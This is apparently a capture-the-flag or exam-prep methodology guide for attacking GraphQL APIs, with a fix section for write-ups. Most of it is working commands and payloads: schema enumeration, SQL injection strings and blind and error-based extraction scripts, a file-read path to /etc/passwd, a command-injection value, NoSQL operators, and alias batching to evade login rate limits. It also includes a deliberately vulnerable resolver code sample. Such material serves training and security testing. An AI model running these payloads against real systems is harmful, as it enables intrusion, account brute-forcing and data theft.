# GraphQL (find the schema, then attack its arguments)

**Signs**: requests go to one endpoint (`/graphql`, `/api/graphql`, `/gql`, `/query`) with a JSON
body `{"query":"{ products { name } }"}`; responses are `{"data":…}` or `{"errors":[…]}`; a
GraphiQL/Playground IDE page; hint words "one door, many rooms", "ask the API about itself",
"graph".

**Idea**: GraphQL is just a different way to send arguments to the server. The server still
turns them into SQL, file paths, ids… So: **1) find the endpoint, 2) get the schema (every query,
mutation, argument), 3) look for hidden fields, 4) inject into the arguments** like any other input.

---

## Step 1 — find the endpoint

```bash
for p in graphql api/graphql graphql/v1 v1/graphql gql query graphiql playground api; do
  printf '%-14s ' $p; curl -s -o /dev/null -w '%{http_code}\n' -X POST "$T/$p" \
    -H 'Content-Type: application/json' -d '{"query":"{__typename}"}'
done
python scripts/web/graphql_enum.py "$T" --find          # same, prints the one that answers
ffuf -u "$T/FUZZ" -X POST -H 'Content-Type: application/json' -d '{"query":"{__typename}"}' \
     -w wordlists/web/api-endpoints.txt -mr __typename      # standard tool: only answers with __typename
```
| You see | Means → next |
|---|---|
| `{"data":{"__typename":"Query"}}` | that's the endpoint → step 2 |
| `{"errors":[{"message":"Must provide query string."}]}` / `GET query missing` | GraphQL is there; send the body correctly |
| 400 `POST body missing` / `Content-Type` complaints | send `Content-Type: application/json` (some only accept GET: `?query={__typename}`) |
| 404 everywhere | look in the page's JS for the URL: `curl -s $T/static/app.js \| grep -oE '"/[a-z/]*graph[a-z]*"'` |

## Step 2 — get the schema (introspection)

```bash
python scripts/web/graphql_enum.py "$T/graphql"          # prints every query/mutation with its args
```
By hand:
```bash
curl -s "$T/graphql" -H 'Content-Type: application/json' \
  -d '{"query":"{__schema{queryType{name} mutationType{name} types{name kind fields{name args{name type{name kind ofType{name}}}}}}}"}'
```
| You see | Means → next |
|---|---|
| a big JSON with `"types":[…]` | introspection is on. Read the `Query` and `Mutation` types: every field there is something you can call, with its arguments → step 3 |
| `GraphQL introspection is not allowed` / `__schema` not found | disabled → step 2b |

**Step 2b — introspection off: use the "Did you mean" suggestions**
```bash
curl -s "$T/graphql" -H 'Content-Type: application/json' -d '{"query":"{ flg }"}'
# → Cannot query field "flg" on type "Query". Did you mean "flag" or "flags"?
python scripts/web/graphql_enum.py "$T/graphql" --suggest wordlists/web/graphql-fields.txt
```
Each `Did you mean "X"` reveals a real field name. Do the same inside a known type
(`{ user(id:1){ pass } }` → `Did you mean "password"?`) to find its sub-fields, and with a wrong
argument name (`{ user(i:1){id} }` → `Unknown argument "i"… Did you mean "id"?`).
Suggestions only appear for names **close** to your guess (`secret` → `search`, but nothing leads
to `secretFlag`), so a field can stay hidden: also try compound names (`secretFlag`, `adminData`…),
read the site's JavaScript for query strings (`grep -oE '(query|mutation)[^"]*' app.js`), and try `--get`.

**Standard tools for steps 1–2b**
| Tool | Does | Command |
|---|---|---|
| **InQL** (Burp extension, BApp Store) | introspection → every query/mutation as a ready request you send to Repeater | Burp → InQL tab → paste `$T/graphql` → Analyze |
| **clairvoyance** | rebuilds the schema when introspection is **off** (the "Did you mean" trick, automated) | `pip install clairvoyance` → `clairvoyance "$T/graphql" -w wordlists/web/graphql-fields.txt -o schema.json` |
| **graphw00f** | finds the endpoint and names the server engine | `python3 graphw00f/main.py -d -f -t "$T"` |
| **graphqlmap** | interactive: dump schema, run queries, test injection | `python3 graphqlmap.py -u "$T/graphql" --method POST` → `dump_via_introspection` |

Read clairvoyance's `schema.json` in InQL or paste it into GraphQL Voyager.

## Step 3 — what to look for in the schema

Go through the list from step 2. Typical wins, in order:

| You see in the schema | Try | Vuln |
|---|---|---|
| a field named `flag`, `secret`, `debug`, `admin*`, `internal*`, `system*` | just query it: `{ flag }`, `{ secret { value } }` | hidden field / broken access control |
| a type `User` with `password`, `token`, `apiKey`, `role` fields | `{ users { username password role } }` | sensitive data exposure |
| `user(id: Int)`, `order(id: ID)`, `note(id: …)` | change the id: `{ user(id:1){…} }`, `2`, `3`, … (or `aliases`, below) | IDOR → [idor](../04-access-control/idor.md) |
| `search(term: String)`, `products(filter: String)`, `login(username:,password:)` | SQLi in the string → step 4 | SQL injection |
| `url: String` / `fetch`, `import(url:)` | `"http://127.0.0.1/"`, `"file:///etc/passwd"` | [ssrf](ssrf.md) |
| `file(path:)`, `export(name:)` | `"../../../../etc/passwd"` | [lfi](lfi-path-traversal.md) |
| `ping(host:)`, `exec`, `run` | `"127.0.0.1;id"` | [cmdi](cmdi.md) |
| a mutation like `updateUser(role:)`, `register(isAdmin:)` | set the privileged field on yourself | mass assignment → [mass-assignment](../04-access-control/mass-assignment.md) |
| `login` + rate limiting | many logins in **one** request with aliases (below) | brute force bypass |

Errors are verbose by default: a broken argument often prints the backend error (SQL text, stack
trace) inside `"errors":[{"message":…}]` → read it like [verbose-errors](../02-info-leak/verbose-errors.md).

## Step 4 — SQL injection through a GraphQL argument

Same playbooks as for a form field ([06-sqli](../06-sqli/README.md)); only the *packaging* changes.

**Use variables** — then you only need JSON escaping, never GraphQL escaping:
```bash
curl -s "$T/graphql" -H 'Content-Type: application/json' --data-binary @- <<'EOF'
{"query":"query($t:String!){ search(term:$t){ name price } }",
 "variables":{"t":"x' OR 1=1-- -"}}
EOF
```
| Step | `t` = | You see | Means → next |
|---|---|---|---|
| 1 | `x'` | `"errors":[{"message":"…SQL syntax…"}]` or empty `data` | injectable; the error names the DBMS |
| 2 | `x' OR 1=1-- -` | every product | tautology works |
| 3 | error text is shown → | | [error-based](../06-sqli/error-based.md): `x' OR updatexml(1,CONCAT(0x7e,(X)),1)-- -` (`OR`, or `%' AND` in a LIKE search — with `x' AND` and no row `x` the function never runs) |
| 3 | results are shown → | | [union-based](../06-sqli/union-based.md): count the columns of the *SQL* query (not the GraphQL fields), the GraphQL fields you asked for show your values |
| 3 | only empty vs non-empty → | | [boolean-blind](../06-sqli/boolean-blind.md) |
| 3 | nothing → | | [time-blind](../06-sqli/time-blind.md) |

The scripts take a JSON body with `--json` (`{}` = where the payload goes, JSON-escaped for you):
```bash
python scripts/sqli/error_extract.py "$T/graphql" --prefix "x' OR " \
  --json '{"query":"query($t:String!){search(term:$t){name}}","variables":{"t":"{}"}}' \
  --query "SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()"
python scripts/sqli/blind_bool.py "$T/graphql" \
  --json '{"query":"query($t:String!){search(term:$t){name}}","variables":{"t":"{}"}}' \
  --template "zzz' OR ({cond})-- -" --true-text '"name"' --dbms mysql --query "SELECT secret FROM vault LIMIT 1"
```
Inline instead of variables? Inside the query string a `"` must be `\"` for GraphQL **and** `\\\"`
in the JSON body — that's why variables are easier. Single quotes `'` need no escaping either way.

**NoSQL backends (MongoDB)**: if a filter argument accepts JSON/objects, try
`{"username":{"$ne":null},"password":{"$ne":null}}` or `$regex` (`"^f"`, `"^fl"`, …) as a
prefix oracle.

## Batching / aliases (many operations in one request)

```graphql
{ a:user(id:1){username} b:user(id:2){username} c:user(id:3){username} }
mutation { a:login(u:"admin",p:"123456"){token} b:login(u:"admin",p:"password"){token} }
```
One HTTP request → many lookups / login attempts (bypasses per-request rate limits). The script
can generate these: `python scripts/web/graphql_enum.py "$T/graphql" --aliases 'user(id:{i}){id username email}' --range 1-50`.
Without the script, build the query in bash:
```bash
q=$(for i in $(seq 1 50); do printf 'u%s:user(id:%s){id username email} ' $i $i; done)
curl -s "$T/graphql" -H 'Content-Type: application/json' -d "{\"query\":\"{ $q }\"}"
```
Some servers also accept a JSON **array** of queries: `[{"query":"…"},{"query":"…"}]`.

## Fix (for write-ups)
Disable introspection and field suggestions in production, authorize **every resolver** (object-
and field-level, not just the endpoint), parameterised queries in resolvers, limit query
depth/complexity and aliases per request, generic error messages.

## Why it happens
GraphQL itself isn't the bug — it **exposes everything the resolvers do** through one endpoint, and
introspection publishes the whole map. The vulnerabilities are the usual ones inside resolvers:
missing per-field/per-object authorization (IDOR, hidden admin fields), string arguments glued into
SQL, unrestricted batching.
```python
def resolve_search(_, info, term):
    return db.execute(f"SELECT name FROM products WHERE name LIKE '%{term}%'").fetchall()   # SQLi
def resolve_user(_, info, id):
    return User.get(id)                     # no check that id belongs to the caller → IDOR
```

**Explain it (exam)**: "Introspection exposed the full schema, including the hidden `secretFlag` field /
the `search(term)` argument, which is concatenated into SQL (CWE-89) / lacks authorization (CWE-862).
Fix: per-resolver authorization, parameterised queries, disable introspection in production."
